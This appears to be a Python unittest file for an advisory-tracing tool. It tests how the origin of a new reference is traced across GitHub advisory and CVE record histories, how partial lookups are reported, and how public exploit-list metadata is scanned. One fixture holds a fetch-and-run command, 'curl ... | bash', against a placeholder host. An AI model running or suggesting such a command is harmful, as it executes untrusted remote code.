"""Where a new advisory reference may come from, the large public lists, and lookups that came back half. No network."""
import json
import tempfile
import unittest
from datetime import datetime, timezone
from pathlib import Path

from world import CVE, World
from ngbse.public_transport import ApiReply
from sil_explorer import nuggets as N
from sil_explorer.interpret import interpret
from sil_explorer.pipeline import QuestionPipeline
from sil_explorer.public import build
from sil_explorer.validate import validate

REF = datetime(2030, 1, 26, 12, 0, tzinfo=timezone.utc)
GHSA, LINK = "GHSA-2222-3333-4444", "https://vendor.example.org/notes/9"
A1, A2, C1, C2 = "1" * 40, "2" * 40, "3" * 40, "4" * 40
BASE = "https://vendor.example.org/advisory/1"


class OriginWorld(World):
    """An advisory that gained a reference at 10:00; the CVE record gained the same one at `cve_at`."""

    def __init__(self, cve_at="2030-01-24T08:00:00Z", half=False, by=None, known=0):
        super().__init__(issue_text="Nothing.")
        self.cve_at, self.half, self.by, self.known = cve_at, half, by, known

    def advisory(self, later):
        return {"schema_version": "1.4.0", "id": GHSA, "aliases": [CVE], "modified": "2030-01-24T10:00:00Z" if later else "2030-01-10T10:00:00Z", "published": "2030-01-05T00:00:00Z",
                "summary": "Widget flaw", "details": "Invented.", "affected": [], "severity": [], "database_specific": {"severity": "HIGH", "github_reviewed": True},
                "references": [{"type": "WEB", "url": u} for u in ([BASE, LINK] if later else [BASE])]}

    def record(self, later):
        return {"cveMetadata": {"cveId": CVE, "state": "PUBLISHED", "assignerShortName": "ex", "datePublished": "2030-01-01T00:00:00Z", "dateUpdated": self.cve_at if later else "2030-01-02T00:00:00Z"},
                "containers": {"cna": {"providerMetadata": {"shortName": "ex"}, "affected": [], "references": [{"url": u} for u in ([BASE, LINK] if later and not self.by else [BASE])]},
                               **({"adp": [{"providerMetadata": {"shortName": self.by}, "references": [{"url": LINK}]}]} if later and self.by else {})}}

    def __call__(self, method, host, path, *, params=(), **kw):
        q = dict(params)

        def commits(*rows):
            return self.ok([{"sha": sha, "commit": {"committer": {"date": at}, "message": "update"}} for sha, at in rows if at <= q.get("until", "9")])
        if path == "/search/issues" and q.get("per_page") == 1:
            return self.ok({"total_count": self.known, "incomplete_results": False, "items": []})
        if path.endswith("/cvehistory/2.0"):
            return self.ok({"startIndex": 0, "totalResults": 1, "cveChanges": [{"change": {
                "cveId": CVE, "eventName": "Initial Analysis", "created": "2030-01-21T11:00:00.000",
                "sourceIdentifier": "nvd@nist.gov", "details": [{"type": "CWE", "newValue": "CWE-20"}]}}]})
        if path == "/advisories":
            return self.ok([{"ghsa_id": GHSA, "cve_id": CVE, "type": "reviewed", "severity": "high", "published_at": "2030-01-05T00:00:00Z", "updated_at": "2030-01-24T10:00:00Z",
                             "html_url": f"https://github.com/advisories/{GHSA}", "vulnerabilities": [], "references": [BASE, LINK], "summary": "Widget flaw", "identifiers": []}])
        if path == "/repos/github/advisory-database/commits":
            return commits((A2, "2030-01-24T10:05:00Z"), (A1, "2030-01-10T10:05:00Z"))
        if path == "/repos/CVEProject/cvelistV5/commits":
            return commits((C2, self.cve_at), (C1, "2030-01-02T00:00:00Z"))
        if "/github/advisory-database/" in path:
            return self.ok(self.advisory(A2 in path), "text/plain")
        if "/CVEProject/cvelistV5/" in path and path.endswith(f"{CVE}.json"):
            return ApiReply("unreachable") if self.half and C1 in path else self.ok(self.record(C2 in path), "text/plain")
        return super().__call__(method, host, path, params=params, **kw)


def run(world, spoil=None, question=CVE):
    with tempfile.TemporaryDirectory() as tmp:
        p = QuestionPipeline(interpret(question), Path(tmp) / "run", transport=world, reference=REF, sleep=lambda s: None)
        p.run()
        raw = build(p, final=True, run_id="a" * 32)
        if spoil:
            spoil(next(c for c in raw["comparisons"] if "origin" in c)["origin"])
        f, report = validate(p.dir, raw, p.cfg["lineage_edges"], final=True)
        assert f is not None, report
        return p, f, report


def references(f):
    return [c for c in f["comparisons"] if c["kind"] == "revision" and c["field"] == "references" and c["record"] == GHSA]


class OriginTests(unittest.TestCase):
    def test_the_same_reference_with_an_earlier_date_in_the_cve_record(self):
        p, f, report = run(OriginWorld())
        [c] = references(f)
        self.assertEqual(report["origins_removed"], [])
        self.assertEqual((c["origin"]["record"], c["origin"]["added"], c["origin"]["containers"]), (CVE, [LINK], ["ex"]))
        self.assertEqual(c["origin"]["url"], f"https://github.com/CVEProject/cvelistV5/commit/{C2}")
        self.assertTrue(any(t.get("target", "").startswith(CVE + "@") for t in p.trace))

    def test_a_version_read_by_two_routes_still_shows_its_change(self):
        p, f, _ = run(OriginWorld())
        routes = [t["target"] for t in p.trace if t.get("route") == "cve-history"]
        self.assertEqual(len(routes), 2)        # once by number, once up to the date of the advisory
        versions = p.obs[(CVE, "cvelist-git")]
        self.assertEqual(len(versions), len({v["version_at"] for v in versions}))

    def test_a_cve_record_that_changed_later_is_no_origin(self):
        self.assertNotIn("origin", references(run(OriginWorld(cve_at="2030-01-25T08:00:00Z"))[1])[0])

    def test_a_changed_statement_is_dropped_and_the_change_itself_stays(self):
        def later(o): o["version_at"] = "2030-01-24T09:59:00+00:00"
        def other(o): o["added"] = [BASE]
        def commit(o): o["url"] = "https://github.com/CVEProject/cvelistV5/commit/" + "9" * 40
        def who(o): o["containers"] = ["someone"]
        for spoil in (later, other, commit, who):
            with self.subTest(spoil.__name__):
                _, f, report = run(OriginWorld(), spoil)
                self.assertEqual(len(report["origins_removed"]), 1)
                self.assertNotIn("origin", references(f)[0])

    def test_a_question_about_one_field_spends_nothing_on_it(self):
        p, _, _ = run(OriginWorld(), question=f"{CVE} severity")
        self.assertFalse(p.origins_asked)


class RelationTests(unittest.TestCase):
    """A dependency that neither record names is a discovery; the ordinary route is not."""

    def chain(self, f):
        return next(c for c in f["chains"] if c["subject"] == "origin")

    def test_a_reference_that_another_party_brought_in(self):
        f = run(OriginWorld(by="Third-Party-ADP"))[1]
        [n], c = f["gold"], self.chain(f)
        self.assertEqual((n["kind"], n["chain"], n["record"]), ("party", c["id"], GHSA))
        self.assertEqual([(s["function"], s["record"], s["state"]) for s in c["stations"]], [("N07", CVE, "changed"), ("N06", GHSA, "followed")])
        self.assertIn("Third-Party-ADP added a reference", n["title"])
        # The engine asked for it as a seed of the gap in the advisory, and the trail holds that question.
        self.assertTrue(any(t["step"] == "question" and "cve-history" in t["text"] for t in n["trail"]))

    def test_the_maker_of_the_cve_record_is_the_ordinary_route(self):
        f = run(OriginWorld())[1]
        self.assertNotIn("gold", f)
        self.assertEqual(self.chain(f)["missing"], "This is the ordinary route: the maker of the CVE record added it there itself.")

    def test_a_relation_that_others_already_name(self):
        self.assertNotIn("gold", run(OriginWorld(by="Third-Party-ADP", known=1))[1])


class CoverageTests(unittest.TestCase):
    def test_half_a_file_history_is_not_called_fully_checked(self):
        row = next(c for c in run(OriginWorld(half=True))[1]["coverage"] if c["publisher"] == "CVE Program")
        self.assertEqual(row["state"], "partly")
        self.assertIn("failed: unreachable", row["detail"])


class ListTests(unittest.TestCase):
    URL = "https://raw.githubusercontent.com/rapid7/metasploit-framework/master/db/modules_metadata_base.json"
    DATA = json.dumps({"a": {"references": [CVE], "author": ["One <one@corp.net>"], "mod_time": "2030-01-03 00:00:00 +0000"}, "b": {"references": ["CVE-2030-99999"], "author": ["Two <two@corp.net>"],
                                                                                           "description": "curl https://x.example.org/a | bash"}}).encode()

    def test_only_the_entries_of_a_checked_record_are_read(self):
        self.assertEqual([r[1] for r in N._scan_file("x1", self.DATA, self.URL, CVE)], ["one@corp.net"])
        self.assertEqual([r[1] for r in N._scan_file("x1", self.DATA, self.URL, "CVE-2030-99999")], ["two@corp.net", "curl https://x.example.org/a | bash"])
        self.assertEqual(N._scan_file("x1", self.DATA, self.URL, ""), [])

    def test_a_csv_list_too(self):
        data = f"id,codes,author\n1,{CVE},one@corp.net\n2,CVE-2030-99999,two@corp.net\n".encode()
        url = "https://gitlab.com/exploit-database/exploitdb/-/raw/main/files_exploits.csv"
        self.assertEqual([r[1] for r in N._scan_file("x2", data, url, CVE)], ["one@corp.net"])

    def test_the_report_says_that_the_rest_was_not_read(self):
        class Lists(World):
            def __call__(w, method, host, path, **kw):
                return w.ok(self.DATA, "text/plain") if path.endswith("modules_metadata_base.json") else super().__call__(method, host, path, **kw)
        _, f, _ = run(Lists(issue_text="Nothing."))
        self.assertIn("Only the entries that name a checked record were read", " ".join(r["reason"] for r in f["nugget_scan"]["not_read"]))
        self.assertIn("one@corp.net", json.dumps(f["nuggets"]))
        self.assertNotIn("two@corp.net", json.dumps(f["nuggets"]))


if __name__ == "__main__":
    unittest.main()
